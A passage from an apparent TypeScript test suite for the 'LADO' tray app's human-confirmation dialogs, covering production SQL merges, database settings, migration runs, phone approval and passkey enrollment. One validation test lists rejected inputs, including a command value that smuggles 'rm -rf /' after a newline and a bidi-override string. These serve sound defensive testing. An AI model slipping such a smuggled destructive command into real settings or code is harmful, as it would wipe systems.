				details: { files: [preMerge, afterDeploy], modified: [], planned: false },
			},
		];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{ integrationPreview: () => json(200, integrationPreview({ items, confirm: ["db_change_unplanned"], recommendation: dbChangeOnly })) },
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const en = trayCatalogs.en;
		// Merging right after the SQL is the only choice (ADR 0013, #31).
		expect(dialogOptions(dialog).buttons).toEqual(["Cancel", "Approve and merge now"]);
		expect(dialogOptions(dialog).defaultId).toBe(1);
		expect(dialogOptions(dialog).detail).toBe(
			[
				"Task: Fix the flaky login test",
				"Head: 1234567890ab",
				"Passed: 2 of 3 verification items",
				"SQL before merge: scripts/migrations/002_orders.sql",
				"    -- b2b2",
				"    ALTER TABLE users",
				"    ADD COLUMN age int;",
				"SQL after deploy: scripts/migrations/003_drop.sql",
				"    -- c3c3",
				"    ALTER TABLE users",
				"    ADD COLUMN age int;",
				"Adds SQL files, but the plan's change kinds do not name db_schema.",
				"",
				`${en["lado.presence.integration.nextDbChanges"]} ${en["lado.presence.integration.nextAfterDeploy"]}`,
				"",
				"Only “Approve and merge now” is possible: the head has production database SQL, which LADO applies before it merges right away.",
			].join("\n"),
		);
		expect(dialogOptions(dialog).detail).not.toContain("never merges");
		expect(calls.map(({ url, init }) => [init.method, new URL(url).pathname, new URL(url).searchParams.get("blobSha")])).toEqual([
			["GET", executionPath, null],
			["POST", `${executionPath}/integration-approve`, null],
			["GET", `${executionPath}/db-changes/file`, BLOB_B],
			["GET", `${executionPath}/db-changes/file`, BLOB_C],
			["POST", `${executionPath}/integration-approve`, null],
		]);
		expectSigned(
			calls[4]!,
			"POST",
			JSON.stringify({ prUrl: PR_URL, headSha: HEAD, verificationSha256: VERIFY_SHA, acknowledge: ["db_change_unplanned"], mergeMode: "merge_now" }),
		);
	});

	it("names an applied file the head changes, keeps the status line without pre-merge SQL, and a file it cannot read", async () => {
		const items: VerifyItem[] = [
			passed,
			protectedBranch,
			{
				kind: "db_changes",
				outcome: "confirm",
				code: "db_change_applied_modified",
				details: {
					files: [afterDeploy],
					modified: [{ path: "scripts/migrations/001_users.sql", appliedBlobSha: BLOB_A, headBlobSha: "", deleted: true }],
					planned: true,
				},
			},
		];
		const { approveIntegration, dialog } = setup(
			{},
			{
				integrationPreview: () => json(200, integrationPreview({ items, confirm: ["db_change_applied_modified"] })),
				dbFile: () => json(404, { error: "not_found", code: "LADO_DB_CHANGE_NOT_FOUND", message: "No such file." }),
			},
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({ status: "approved" });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail?.split("\n").slice(3)).toEqual([
			"SQL after deploy: scripts/migrations/003_drop.sql",
			"Changes or deletes SQL files LADO applied already (1); LADO never runs them again: scripts/migrations/001_users.sql",
			"",
			// Without pre-merge SQL both choices stay (#31).
			`${en["lado.presence.integration.nextStatus"]} ${en["lado.presence.integration.nextMerge"]} ${en["lado.presence.integration.nextAfterDeploy"]}`,
			"",
			"LADO recommends “Approve and merge now”: nothing holds the merge back.",
		]);
	});

	it("does not ask while a secret the settings name has no value", async () => {
		const items: VerifyItem[] = [
			passed,
			{ kind: "db_changes", outcome: "fail", code: "db_change_secrets_missing", details: { files: [preMerge], modified: [], planned: true } },
		];
		const { approveIntegration, calls, dialog } = setup(
			{},
			{ integrationPreview: () => json(200, integrationPreview({ outcome: "fail", items, confirm: [] })) },
		);
		await expect(approveIntegration({ sessionId: "demo-7" })).resolves.toMatchObject({
			status: "error",
			code: "LADO_INTEGRATION_NOT_READY",
			details: { reasons: ["db_change_secrets_missing"] },
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
	});

	it("words the SQL lines from main's catalog in every language", async () => {
		const items: VerifyItem[] = [
			passed,
			{ kind: "db_changes", outcome: "pass", details: { files: [preMerge], modified: [], planned: true } },
		];
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { approveIntegration, dialog } = setup(
				{ locale: () => locale },
				{ integrationPreview: () => json(200, integrationPreview({ items, confirm: [], recommendation: dbChangeOnly })) },
			);
			await approveIntegration({ sessionId: "demo-7" });
			const catalog = trayCatalogs[locale];
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toContain(catalog["lado.presence.integration.dbFilePreMerge"].replace("{{path}}", preMerge.path));
			expect(detail, locale).toContain(catalog["lado.presence.integration.nextDbChanges"]);
			expect(detail, locale).not.toContain(catalog["lado.presence.integration.nextStatus"]);
			expect(detail, locale).not.toContain(catalog["lado.presence.integration.nextMerge"]);
			expect(detail, locale).toContain(catalog["lado.presence.integration.reasonDbChange"]);
			expect(dialogOptions(dialog).buttons, locale).toEqual([catalog["lado.presence.cancel"], catalog["lado.presence.integration.approveAndMerge"]]);
		}
	});
});

// LADO fork: a repository's production database change settings run a
// command with secrets against the production database (#97), so only the
// human may change them.
describe("changing the database change settings", () => {
	const settingsPath = "/api/v1/lado/projects/demo/db-changes/settings";
	const SECRET = "s3cret-PASS-value";
	const command = 'psql "$LADO_DB_DSN" -v ON_ERROR_STOP=1 --single-transaction -f {file}';
	const change = {
		projectId: "demo",
		repo: "",
		enabled: true,
		paths: ["scripts/migrations/*.sql", "db/*.sql"],
		command: `  ${command} `,
		timeoutMinutes: 15,
		secretNames: ["LADO_DB_DSN", "LADO_DB_PASSWORD"],
		secrets: { set: { LADO_DB_PASSWORD: SECRET } },
	};

	it("reads the settings, names only what changes without a secret's value, then signs the change against them", async () => {
		const { changeDbChanges, calls, dialog, window } = setup();
		// The renderer cannot add fields or name the base.
		const result = await changeDbChanges({ ...change, base: "0".repeat(64), extra: "ignored" });

		expect(result).toEqual({ status: "changed", settings: dbSettingsResponse([dbRepo({ sha256: "0".repeat(64) })]) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Change the production database settings of demo?",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail).toBe(
			[
				"SQL paths: scripts/migrations/*.sql → scripts/migrations/*.sql, db/*.sql",
				`Command: psql "$LADO_DB_DSN" -v ON_ERROR_STOP=1 -f {file}\n→ ${command}`,
				"Time limit per file: 10 → 15 min",
				"Secret names added: LADO_DB_PASSWORD",
				"New values stored for: LADO_DB_PASSWORD (values are not shown)",
				en["lado.presence.dbChanges.baseline"],
				"",
				en["lado.presence.dbChanges.detail"].replace("{{id}}", "demo"),
			].join("\n"),
		);
		expect(JSON.stringify(dialogOptions(dialog))).not.toContain(SECRET);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		expectSigned(
			calls[1]!,
			"PUT",
			JSON.stringify({
				repo: "",
				enabled: true,
				paths: change.paths,
				command,
				timeoutMinutes: 15,
				secretNames: change.secretNames,
				secrets: { set: { LADO_DB_PASSWORD: SECRET } },
				base: DB_SETTINGS_SHA,
			}),
		);
	});

	it("names turning a workspace repository on, with the files it records as applied", async () => {
		const back = dbRepo({
			repo: "back",
			name: "back",
			enabled: false,
			paths: [],
			command: "",
			secretNames: [],
			storedSecretNames: [],
			sha256: "",
			baselineCommit: undefined,
			enabledAt: undefined,
			updatedAt: undefined,
		});
		const { changeDbChanges, calls, dialog } = setup({}, { dbSettings: () => json(200, dbSettingsResponse([dbRepo(), back])) });
		await changeDbChanges({ ...change, repo: "back", paths: ["sql/*.sql"], timeoutMinutes: 0, secretNames: ["LADO_DB_DSN"], secrets: undefined });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).message).toBe("Change the production database settings of back?");
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]).toBe(
			[
				en["lado.presence.dbChanges.turnOn"],
				"SQL paths: — → sql/*.sql",
				`Command: —\n→ ${command}`,
				"Secret names added: LADO_DB_DSN",
				en["lado.presence.dbChanges.baseline"],
			].join("\n"),
		);
		// A repository that never saved settings has no base.
		expect(JSON.parse(String(calls[1]!.init.body))).toMatchObject({ repo: "back", base: "" });
		expect(JSON.parse(String(calls[1]!.init.body))).not.toHaveProperty("secrets");
	});

	it("names turning off and deleting stored values", async () => {
		const current = dbRepo();
		const { changeDbChanges, calls, dialog } = setup();
		await changeDbChanges({ ...current, projectId: "demo", enabled: false, secrets: { remove: ["LADO_DB_DSN"] } });
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).detail?.split("\n\n")[0]).toBe(
			[en["lado.presence.dbChanges.turnOff"], "Stored values deleted for: LADO_DB_DSN"].join("\n"),
		);
		expect(JSON.parse(String(calls[1]!.init.body))).toMatchObject({ enabled: false, secrets: { remove: ["LADO_DB_DSN"] } });
	});

	it("returns the settings without asking when nothing changes", async () => {
		const current = dbRepo();
		const { changeDbChanges, calls, dialog } = setup();
		await expect(changeDbChanges({ ...current, projectId: "demo", secrets: { remove: ["OTHER_NAME"] } })).resolves.toEqual({
			status: "changed",
			settings: dbSettingsResponse(),
		});
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("sends nothing when the human cancels", async () => {
		const { changeDbChanges, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(changeDbChanges(change)).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an untrusted sender and settings the daemon would refuse, without asking", async () => {
		const untrusted = setup();
		await expect(untrusted.changeDbChanges(change, { id: 99 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();

		const invalid: [unknown, string][] = [
			[{ ...change, projectId: "../demo" }, "LADO_PROJECT_ID_INVALID"],
			[null, "LADO_PROJECT_ID_INVALID"],
			[{ ...change, enabled: "yes" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, command: "psql -f {file}\nrm -rf /" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, command: "psql -f {file} ‮" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, paths: Array.from({ length: 11 }, (_, i) => `db/${i}.sql`) }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, paths: ["db/*.sql\nTurn off"] }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, timeoutMinutes: 121 }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secretNames: ["lado_db_dsn"] }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { OTHER_NAME: "x" } } }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { LADO_DB_PASSWORD: "line\nbreak" } } }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { LADO_DB_PASSWORD: 7 } } }, "LADO_DB_CHANGE_INVALID"],
			[{ ...change, secrets: { set: { LADO_DB_PASSWORD: "x" }, remove: ["LADO_DB_PASSWORD"] } }, "LADO_DB_CHANGE_INVALID"],
		];
		for (const [input, code] of invalid) {
			const { changeDbChanges, dialog, fetch } = setup();
			await expect(changeDbChanges(input), JSON.stringify(input)).resolves.toMatchObject({ status: "error", code });
			expect(fetch, JSON.stringify(input)).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a repository the project does not list or settings it cannot read", async () => {
		const cases: [string, unknown, Routes, string][] = [
			["another repository", { ...change, repo: "other" }, {}, "LADO_DB_CHANGE_INVALID"],
			["unreadable settings", change, { dbSettings: () => json(200, { projectId: "demo", repositories: [{ repo: "" }], sha256: "" }) }, UNREADABLE],
			["another project", change, { dbSettings: () => json(200, { ...dbSettingsResponse(), projectId: "other" }) }, UNREADABLE],
		];
		for (const [name, input, routes, code] of cases) {
			const { changeDbChanges, calls, dialog } = setup({}, routes);
			await expect(changeDbChanges(input), name).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const refusal = {
			error: "conflict",
			code: "LADO_DB_CHANGE_BASELINE_FAILED",
			message: "LADO could not read the default branch to record its SQL files as applied, so the settings were not saved: fetch failed",
			details: { repo: "", reason: "fetch failed" },
		};
		const { changeDbChanges } = setup({}, { dbSettingsPut: () => json(409, refusal) });
		await expect(changeDbChanges(change)).resolves.toEqual({
			status: "error",
			code: refusal.code,
			message: refusal.message,
			details: refusal.details,
		});
	});

	it("words the change from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { changeDbChanges, dialog } = setup({ locale: () => locale });
			await changeDbChanges({ ...dbRepo(), projectId: "demo", enabled: false });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.dbChanges.title"].replace("{{repo}}", "demo"),
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.change"]],
				detail: [catalog["lado.presence.dbChanges.turnOff"], catalog["lado.presence.dbChanges.detail"].replace("{{id}}", "demo")].join("\n\n"),
			});
		}
	});
});

// LADO fork: applying a pull request's SQL by hand runs it against the
// production database (#97), so only the human may start it.
describe("applying database changes", () => {
	const changesPath = "/api/v1/lado/executions/demo-7/db-changes";
	const request = { sessionId: "demo-7", prUrl: PR_URL, phase: "pre_merge" };

	it("reads the run's database changes, names each file with whether it runs, then signs the files it read", async () => {
		const { applyDbChanges, calls, dialog, window } = setup();
		// The renderer cannot name the head or the files.
		const result = await applyDbChanges({ ...request, headSha: "0".repeat(40), files: [] });

		expect(result).toEqual({ status: "queued", run: dbRun({ state: "queued" }) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Apply this pull request's SQL again and merge it?",
				buttons: ["Cancel", "Apply"],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		expect(dialogOptions(dialog).detail).toBe(
			[
				`Pull request: ${PR_URL}`,
				"Head: 1234567890ab",
				"",
				"Applied already, skipped: scripts/migrations/001_users.sql",
				"Failed before, runs again: scripts/migrations/002_orders.sql",
				"",
				trayCatalogs.en["lado.presence.dbApply.nextApproval"],
			].join("\n"),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${changesPath}`],
			["POST", `${BASE}${changesPath}/apply`],
		]);
		expectSigned(
			calls[1]!,
			"POST",
			JSON.stringify({
				prUrl: PR_URL,
				headSha: HEAD,
				phase: "pre_merge",
				files: [
					{ path: "scripts/migrations/001_users.sql", blobSha: BLOB_A, phase: "pre_merge" },
					{ path: "scripts/migrations/002_orders.sql", blobSha: BLOB_B, phase: "pre_merge" },
				],
			}),
		);
	});

	it("names after-deploy SQL with its repository and says LADO cannot tell the deploy", async () => {
		const pr = dbPR({ repo: "back", runs: [dbRun({ kind: "after_deploy", trigger: "after_merge", state: "awaiting_human" })] });
		const { applyDbChanges, calls, dialog } = setup({}, { dbChanges: () => json(200, dbExecution([pr])) });
		await applyDbChanges({ ...request, phase: "after_deploy" });
		expect(dialogOptions(dialog).message).toBe("Apply the after-deploy SQL?");
		expect(dialogOptions(dialog).detail).toBe(
			[
				`Pull request: ${PR_URL}`,
				"Repository: back",
				"Head: 1234567890ab",
				"",
				"Runs: scripts/migrations/003_drop.sql",
				"",
				trayCatalogs.en["lado.presence.dbApply.nextAfterDeploy"],
			].join("\n"),
		);
		expect(JSON.parse(String(calls[1]!.init.body)).files).toEqual([
			{ path: "scripts/migrations/003_drop.sql", blobSha: BLOB_C, phase: "after_deploy" },
		]);
	});

	it("warns about an interrupted file of a pull request merged outside LADO", async () => {
		const pr = dbPR({
			runs: [],
			files: [dbFile("scripts/migrations/001_users.sql", BLOB_A, { status: "interrupted", attempts: 1 })],
		});
		const { applyDbChanges, dialog } = setup({}, { dbChanges: () => json(200, dbExecution([pr])) });
		await applyDbChanges(request);
		const en = trayCatalogs.en;
		expect(dialogOptions(dialog).message).toBe(en["lado.presence.dbApply.titleMerged"]);
		expect(dialogOptions(dialog).detail?.split("\n\n").slice(1)).toEqual([
			"Interrupted, runs again: scripts/migrations/001_users.sql",
			en["lado.presence.dbApply.nextMerged"],
			en["lado.presence.dbApply.interruptedWarning"],
		]);
	});

	it("says LADO only merges again when every file is applied and the merge failed", async () => {
		const pr = dbPR({
			files: [dbFile("scripts/migrations/001_users.sql", BLOB_A, { status: "applied", attempts: 1 })],
			runs: [dbRun({ state: "merge_failed" })],
		});
		const { applyDbChanges, dialog } = setup({}, { dbChanges: () => json(200, dbExecution([pr])) });
		await expect(applyDbChanges(request)).resolves.toMatchObject({ status: "queued" });
		expect(dialogOptions(dialog).detail?.split("\n\n").at(-1)).toBe(trayCatalogs.en["lado.presence.dbApply.nextMergeOnly"]);
	});

	it("does not ask about SQL LADO applies now, applied already or does not know", async () => {
		const cases: [string, unknown, DbPR[], string][] = [
			["a queued run", request, [dbPR({ runs: [dbRun({ state: "queued" })] })], "LADO_DB_CHANGE_RUN_STATE"],
			["a done run", request, [dbPR({ runs: [dbRun({ state: "done" })] })], "LADO_DB_CHANGE_RUN_STATE"],
			[
				"a file being applied",
				request,
				[dbPR({ files: [dbFile("scripts/migrations/002_orders.sql", BLOB_B, { status: "applying" })] })],
				"LADO_DB_CHANGE_RUN_STATE",
			],
			[
				"after-deploy SQL applied already",
				{ ...request, phase: "after_deploy" },
				[dbPR({ runs: [], files: [dbFile("scripts/migrations/003_drop.sql", BLOB_C, { phase: "after_deploy", status: "applied" })] })],
				"LADO_DB_CHANGE_RUN_STATE",
			],
			["another pull request", { ...request, prUrl: "https://github.com/acme/demo/pull/8" }, [dbPR()], "LADO_DB_CHANGE_NOT_FOUND"],
			["no file of the phase", request, [dbPR({ files: [dbFile("a.sql", BLOB_C, { phase: "after_deploy" })] })], "LADO_DB_CHANGE_NOT_FOUND"],
			["no head", request, [dbPR({ headSha: "" })], "LADO_DB_CHANGE_NOT_FOUND"],
		];
		for (const [name, input, prs, code] of cases) {
			const { applyDbChanges, calls, dialog } = setup({}, { dbChanges: () => json(200, dbExecution(prs)) });
			await expect(applyDbChanges(input), name).resolves.toMatchObject({ status: "error", code });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
		const unreadable = setup({}, { dbChanges: () => json(200, { sessionId: "demo-7", prs: [{ prUrl: PR_URL }] }) });
		await expect(unreadable.applyDbChanges(request)).resolves.toMatchObject({ code: UNREADABLE });
		expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("refuses an untrusted sender and a request without its pull request or phase", async () => {
		const untrusted = setup();
		await expect(untrusted.applyDbChanges(request, { id: 99 })).resolves.toMatchObject({ code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(untrusted.fetch).not.toHaveBeenCalled();
		const invalid: [unknown, string][] = [
			[{ ...request, sessionId: "../demo" }, "LADO_SESSION_ID_INVALID"],
			[{ ...request, prUrl: "" }, "LADO_DB_CHANGE_INVALID"],
			[{ ...request, prUrl: `${PR_URL}\nApply` }, "LADO_DB_CHANGE_INVALID"],
			[{ ...request, phase: "later" }, "LADO_DB_CHANGE_INVALID"],
		];
		for (const [input, code] of invalid) {
			const { applyDbChanges, fetch, dialog } = setup();
			await expect(applyDbChanges(input), JSON.stringify(input)).resolves.toMatchObject({ status: "error", code });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("sends nothing when the human cancels, and returns the daemon's refusal", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.applyDbChanges(request)).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const refusal = { error: "conflict", code: "LADO_DB_CHANGE_RUN_STATE", message: "The database change run is not in a state the request may change." };
		const refused = setup({}, { dbApply: () => json(409, refusal) });
		await expect(refused.applyDbChanges(request)).resolves.toEqual({ status: "error", code: refusal.code, message: refusal.message });
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { applyDbChanges, dialog } = setup({ locale: () => locale });
			await applyDbChanges(request);
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.dbApply.titleApproval"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.dbApply.apply"]],
			});
			expect(dialogOptions(dialog).detail, locale).toContain(catalog["lado.presence.dbApply.nextApproval"]);
		}
	});
});

describe("turning phone approval on", () => {
	const enablePath = "/api/v1/lado/phone/enable";

	it("reads the state, names the address and what stays on the desktop, then signs {}", async () => {
		const { enablePhone, calls, dialog, window } = setup({}, { phoneStatus: () => json(200, phoneStatus({ origin: PHONE_ORIGIN, servePort: 8444 })) });
		// The renderer cannot add fields or headers.
		const result = await enablePhone({ extra: "ignored", headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "enabled", phone: phoneStatus({ enabled: true, listening: true }) });
		const en = trayCatalogs.en;
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.phone.enableTitle"],
				buttons: ["Cancel", en["lado.presence.phone.turnOn"]],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		expect(dialogOptions(dialog).detail).toContain(PHONE_ORIGIN);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}/api/v1/lado/phone/status`],
			["POST", `${BASE}${enablePath}`],
		]);
		expectSigned(calls[1]!, "POST", "{}");
	});

	it("names the serve port the daemon reports when phone approval was never on", async () => {
		const { enablePhone, dialog } = setup({ locale: () => "ko" }, { phoneStatus: () => json(200, phoneStatus({ servePort: 9443 })) });
		await enablePhone();
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({ message: ko["lado.presence.phone.enableTitle"] });
		expect(dialogOptions(dialog).detail).toContain("9443");
		expect(dialogOptions(dialog).detail).not.toContain("8444");
		expect(ko["lado.presence.phone.enableTitle"]).not.toBe(trayCatalogs.en["lado.presence.phone.enableTitle"]);
	});

	it("refuses a state without a serve port rather than guessing one", async () => {
		for (const servePort of [0, -1, 1.5, 70000]) {
			const { enablePhone, dialog, calls } = setup({}, { phoneStatus: () => json(200, phoneStatus({ servePort })) });
			await expect(enablePhone(), String(servePort)).resolves.toMatchObject({ status: "error", code: "LADO_PRESENCE_ANSWER_UNREADABLE" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
	});

	it("refuses an untrusted sender before it reads or asks anything", async () => {
		const { enablePhone, fetch, dialog } = setup();
		await expect(enablePhone({}, { id: 99 })).resolves.toMatchObject({ status: "error", code: "LADO_PRESENCE_UNTRUSTED_SENDER" });
		expect(fetch).not.toHaveBeenCalled();
		expect(dialog.showMessageBox).not.toHaveBeenCalled();
	});

	it("returns the state without asking when it is on and listening, and refuses off Linux", async () => {
		const on = phoneStatus({ enabled: true, listening: true, origin: PHONE_ORIGIN });
		const listening = setup({}, { phoneStatus: () => json(200, on) });
		await expect(listening.enablePhone()).resolves.toEqual({ status: "enabled", phone: on });
		expect(listening.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(listening.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const other = setup({}, { phoneStatus: () => json(200, phoneStatus({ supported: false })) });
		await expect(other.enablePhone()).resolves.toMatchObject({ status: "error", code: "LADO_PHONE_UNSUPPORTED" });
		expect(other.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(other.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("signs nothing when the human cancels, and returns the daemon's refusal", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.enablePhone()).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const refusal = { error: "conflict", code: "LADO_PHONE_PORT_TAKEN", message: "Tailscale serve port 8444 already serves something else.", details: { port: 8444 } };
		const refused = setup({}, { phoneEnable: () => json(409, refusal) });
		await expect(refused.enablePhone()).resolves.toEqual({ status: "error", code: refusal.code, message: refusal.message, details: refusal.details });
	});
});

describe("enrolling a phone passkey", () => {
	const lookupPath = "/api/v1/lado/phone/pairings/lookup";
	const passkeysPath = "/api/v1/lado/phone/passkeys";

	it("looks the pairing up by the code, shows the phone's facts, then signs the code and the credential", async () => {
		const { enrollPhone, calls, dialog, window } = setup();
		// Spaces and dashes are how people copy the code; the renderer cannot add fields.
		const result = await enrollPhone({ code: " 1234-5678 ", credentialSha256: "f".repeat(64), extra: "ignored" });

		expect(result).toEqual({ status: "enrolled", passkey: phonePasskey });
		const en = trayCatalogs.en;
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.phone.enrollTitle"],
				buttons: ["Cancel", en["lado.presence.phone.enroll"]],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		const detail = String(dialogOptions(dialog).detail);
		for (const fact of ["iPhone", "owner@example.com", CREDENTIAL_SHA.slice(0, 8)]) expect(detail).toContain(fact);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${lookupPath}`],
			["POST", `${BASE}${passkeysPath}`],
		]);
		// The lookup needs no proof; the enrollment signs what the lookup returned.
		expectUnsigned(calls[0]!, "POST", `{"code":"12345678"}`);
		expectSigned(calls[1]!, "POST", `{"code":"12345678","credentialSha256":"${CREDENTIAL_SHA}"}`);
	});

	it("refuses an untrusted sender and anything but eight digits before it reads anything", async () => {
		const untrusted = setup();
		await expect(untrusted.enrollPhone({ code: "12345678" }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();

		for (const code of ["1234567", "123456789", "1234567a", "１２３４５６７８", "1234_5678", "", 12345678, null]) {
			const { enrollPhone, fetch, dialog } = setup();
			await expect(enrollPhone({ code }), JSON.stringify(code)).resolves.toMatchObject({ status: "error", code: "LADO_PHONE_CODE_INVALID" });
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("signs nothing when the lookup fails or its answer cannot be read", async () => {
		const wrong = { error: "validation", code: "LADO_PHONE_PAIRING_CODE_WRONG", message: "That code does not match the phone.", details: { remaining: 4 } };
		const refused = setup({}, { phoneLookup: () => json(400, wrong) });
		await expect(refused.enrollPhone({ code: "12345678" })).resolves.toEqual({ status: "error", code: wrong.code, message: wrong.message, details: wrong.details });
		expect(refused.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(refused.calls).toHaveLength(1);

		for (const pairing of [phonePairing({ credentialSha256: "not-a-sha" }), { deviceHint: "iPhone" }]) {
			const unreadable = setup({}, { phoneLookup: () => json(200, pairing) });
			await expect(unreadable.enrollPhone({ code: "12345678" })).resolves.toMatchObject({ status: "error", code: UNREADABLE });
			expect(unreadable.dialog.showMessageBox).not.toHaveBeenCalled();
			expect(unreadable.calls).toHaveLength(1);
		}
	});

	it("keeps line breaks and direction controls in the phone's facts out of the dialog", async () => {
		const { enrollPhone, dialog } = setup({}, { phoneLookup: () => json(200, phonePairing({ deviceHint: "iPhone\nFingerprint: 00000000", login: "a\u202eb@example.com" })) });
		await enrollPhone({ code: "12345678" });
		const detail = String(dialogOptions(dialog).detail);
		expect(detail).not.toContain("iPhone\nFingerprint");
		expect(detail).not.toContain("\u202e");
	});

	it("signs nothing when the human cancels", async () => {
		const { enrollPhone, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(enrollPhone({ code: "12345678" })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ url }) => new URL(url).pathname)).toEqual([lookupPath]);
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { enrollPhone, dialog } = setup({ locale: () => locale });
			await enrollPhone({ code: "12345678" });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.phone.enrollTitle"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.phone.enroll"]],
			});
		}
	});
});

describe("confirming a terminal orchestrator's relay", () => {
	const relayPath = `/api/v1/lado/relays/${RELAY_ID}`;

	it("reads the relay, shows the whole instruction, then signs the worker and the instruction's sha256", async () => {
		const { confirmRelay, calls, dialog, window } = setup();
		// The renderer gives only the relay id; anything else is ignored.
		const result = await confirmRelay({ relayId: RELAY_ID, instruction: "something else" });

		expect(result).toEqual({ status: "sent", relay: relayRecord({ state: "delivered" }) });
		const en = trayCatalogs.en;
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: en["lado.presence.relay.title"],
				buttons: ["Cancel", en["lado.presence.relay.send"]],
				defaultId: 0,
				cancelId: 0,
			}),
		);
		const detail = String(dialogOptions(dialog).detail);
